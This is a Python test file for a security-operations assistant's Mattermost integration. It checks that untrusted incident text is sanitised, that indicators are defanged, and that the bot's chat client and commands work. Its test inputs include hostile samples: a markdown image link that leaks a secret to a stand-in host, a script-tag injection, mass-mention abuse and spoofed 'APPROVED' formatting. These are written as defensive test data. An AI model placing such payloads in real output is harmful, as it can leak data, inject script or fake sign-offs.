"""The war room: what the bot posts is safe, and the commands talk to Mattermost correctly."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest
import respx
from pydantic import SecretStr
from typer.testing import CliRunner

from soc_assistant.chat import ChatError, Mattermost, Threads, safe, triage_card
from soc_assistant.cli import app
from soc_assistant.config import Settings, get_settings
from soc_assistant.response import audit_log
from soc_assistant.triage import Triager
from soc_assistant.triage.schemas import TechniqueCheck
from tests.test_cli import _offline
from tests.test_triage import TRANSFER, honeytoken_incident, kb, lab, scripted

API = "http://localhost:8065/api/v4"
ZW = "​"
runner = CliRunner()


@pytest.mark.parametrize(
    ("hostile", "must_not_contain"),
    [
        ("see ![x](https://evil.example/?q=SECRET)", ["![", "](", "https://", "evil.example"]),
        ("[runbook](http://evil.example/rb)", ["[runbook](", "http://"]),
        ("@channel @all @here wake up", ["@channel", "@all", "@here"]),
        ("ping ~soc-leads", ["~soc-leads"]),
        ("| # | fake | row |", ["| #"]),
        ("**APPROVED** by `soc-lead`", ["**APPROVED**", "`soc-lead`"]),
        ("line one\n#### fake card\n> quote", ["\n", "#### fake"]),
        ("visit www.evil.com today", ["www.evil.com"]),
        ("<script>alert(1)</script>", ["<script>"]),
    ],
)
def test_untrusted_text_cannot_format_link_or_mention(
    hostile: str, must_not_contain: list[str]
) -> None:
    shown = safe(hostile)
    for needle in must_not_contain:
        assert needle not in shown


def test_safe_defangs_the_incidents_indicators_and_keeps_text_readable() -> None:
    shown = safe("Block 192.0.2.66 on srv-web-01 now", ["192.0.2.66"])
    assert shown == "Block 192\\[.\\]0\\[.\\]2\\[.\\]66 on srv-web-01 now"
    assert safe("x" * 50, limit=10) == "x" * 9 + "…"
    assert safe("a@b") == f"a\\@{ZW}b"


def _triage() -> Any:
    llm = scripted(TechniqueCheck(matching_sentence=TRANSFER, shows_technique=True))
    return Triager(llm, kb(), Settings(_env_file=None)).triage(
        honeytoken_incident(), lab().events_by_id
    )


def test_the_triage_card() -> None:
    triage = _triage()
    actions = [
        {
            "step": 1,
            "phase": "containment",
            "action": "Block 192.0.2.66 ![x](https://evil.example/?q=1) @channel",
            "target": "ip:192.0.2.66",
            "risk": "medium",
            "policy": "approval",
        }
    ]
    card = triage_card(honeytoken_incident(), triage, actions, "qwen/qwen4-35b-a3b")
    assert card.startswith("#### 🔴 INC-")
    assert "| 1 | containment | Block 192\\[.\\]0\\[.\\]2\\[.\\]66" in card
    assert "| ip:192\\[.\\]0\\[.\\]2\\[.\\]66 | medium | one analyst |" in card
    assert "@channel" not in card
    assert "https://" not in card
    assert "Proposed response" in card


@respx.mock
def test_the_client() -> None:
    settings = Settings(_env_file=None, chat_token=SecretStr("tok"))
    respx.get(f"{API}/users/me").mock(httpx.Response(200, json={"username": "socassist"}))
    respx.get(f"{API}/teams/name/soc/channels/name/soc-leads").mock(
        httpx.Response(200, json={"id": "L"})
    )
    respx.get(f"{API}/channels/L/members").mock(
        httpx.Response(200, json=[{"user_id": "u1"}, {"user_id": "b1"}])
    )
    respx.post(f"{API}/users/ids").mock(
        httpx.Response(200, json=[{"username": "carol"}, {"username": "socassist", "is_bot": True}])
    )
    posted = respx.post(f"{API}/posts").mock(httpx.Response(201, json={"id": "P"}))
    patched = respx.put(f"{API}/posts/P/patch").mock(httpx.Response(200, json={}))
    respx.get(f"{API}/users/u1").mock(httpx.Response(200, json={"username": "carol"}))
    with Mattermost(settings) as chat:
        assert chat.me()["username"] == "socassist"
        assert chat.usernames(chat.channel_id("soc-leads")) == {"carol"}
        assert chat.post("C", "hi", root_id="R", props={"a": 1}) == {"id": "P"}
        chat.update("P", "edited", props={})
        assert chat.username("u1") == "carol"
        assert chat.permalink("P") == "http://localhost:8065/soc/pl/P"
    assert json.loads(posted.calls[0].request.content) == {
        "channel_id": "C",
        "message": "hi",
        "root_id": "R",
        "props": {"a": 1},
    }
    assert posted.calls[0].request.headers["Authorization"] == "Bearer tok"
    assert json.loads(patched.calls[0].request.content) == {
        "id": "P",
        "message": "edited",
        "props": {},
    }


@respx.mock
def test_the_client_reports_failures() -> None:
    with pytest.raises(ChatError, match="SOCA_CHAT_TOKEN"):
        Mattermost(Settings(_env_file=None))
    respx.get(f"{API}/users/me").mock(httpx.Response(401))
    bad = Mattermost(Settings(_env_file=None, chat_token=SecretStr("bad")))
    with bad, pytest.raises(ChatError, match="GET /users/me failed"):
        bad.me()


def test_threads(tmp_path: Path) -> None:
    threads = Threads(tmp_path / "t.json")
    assert threads.get("INC-1") is None
    threads.set("INC-1", "R1")
    threads.set("INC-2", "R2")
    assert threads.get("INC-1") == "R1"
    assert threads.incident_of("R2") == "INC-2"
    assert threads.incident_of("nope") is None


@respx.mock
def test_chat_commands(monkeypatch, tmp_path: Path) -> None:  # type: ignore[no-untyped-def]
    _offline(monkeypatch, tmp_path)
    monkeypatch.setenv("SOCA_CHAT_TOKEN", "tok")
    get_settings.cache_clear()
    respx.get(f"{API}/users/me").mock(httpx.Response(200, json={"username": "socassist"}))
    respx.get(f"{API}/teams/name/soc/channels/name/soc-incidents").mock(
        httpx.Response(200, json={"id": "C"})
    )
    respx.get(f"{API}/teams/name/soc/channels/name/soc-leads").mock(
        httpx.Response(200, json={"id": "L"})
    )
    respx.get(f"{API}/channels/L/members").mock(httpx.Response(200, json=[]))
    posted = respx.post(f"{API}/posts").mock(httpx.Response(201, json={"id": "ROOT"}))

    checked = runner.invoke(app, ["chat", "check"])
    assert checked.exit_code == 0, checked.output
    assert "bot socassist" in checked.output

    listed = json.loads(
        runner.invoke(app, ["incidents", "-f", "tests/fixtures/wazuh", "--json"]).output
    )
    target = next(i["id"] for i in listed if len(i["hosts"]) == 2)
    args = ["chat", "post", "-i", target, "-f", "tests/fixtures/wazuh"]
    first = runner.invoke(app, args)
    assert first.exit_code == 0, first.output
    assert "Posted: http://localhost:8065/soc/pl/ROOT" in first.output
    card = json.loads(posted.calls[0].request.content)["message"]
    assert target in card
    # The critical incident mentions the team, in the thread, with its id and severity only.
    mention = json.loads(posted.calls[1].request.content)
    assert mention["root_id"] == "ROOT"
    assert mention["message"] == (
        f"@channel 🔴 New **critical** incident {target}: http://localhost:8065/soc/pl/ROOT"
    )
    again = runner.invoke(app, args)  # one thread per incident
    assert "already has its thread" in again.output
    assert len(posted.calls) == 2
    events = [e.event for e in audit_log(get_settings()).entries()]
    assert events.count("chat.thread") == 1


@respx.mock
def test_chat_check_reports_an_unreachable_war_room(monkeypatch, tmp_path: Path) -> None:  # type: ignore[no-untyped-def]
    _offline(monkeypatch, tmp_path)
    monkeypatch.setenv("SOCA_CHAT_TOKEN", "tok")
    get_settings.cache_clear()
    respx.get(f"{API}/users/me").mock(side_effect=httpx.ConnectError("refused"))
    result = runner.invoke(app, ["chat", "check"])
    assert result.exit_code == 1
    assert "War room not ready" in result.output
    post = runner.invoke(app, ["chat", "post", "-i", "x", "-f", "tests/fixtures/wazuh"])
    assert post.exit_code == 1


def test_who_is_told_and_when() -> None:
    from soc_assistant.chat.cards import notify_text, should_notify

    assert should_notify("critical", "high")
    assert not should_notify("medium", "high")
    assert should_notify("high", "high", was="medium")  # it crossed the threshold: tell
    assert not should_notify("critical", "high", was="high")  # already told at high
    text = notify_text("INC-1", "high", ["@alice", "@bob"], "http://mm/pl/R", was="medium")
    assert text == "@alice @bob 🟠 INC-1 is now **high** (was medium): http://mm/pl/R"
    assert Settings(_env_file=None, chat_notify=[]).chat_notify == []
    for bad in (["channel"], ["@Alice"], ["@alice ~soc-leads"], ["@all\n**hi**"]):
        with pytest.raises(ValueError, match="not a Mattermost mention"):
            Settings(_env_file=None, chat_notify=bad)
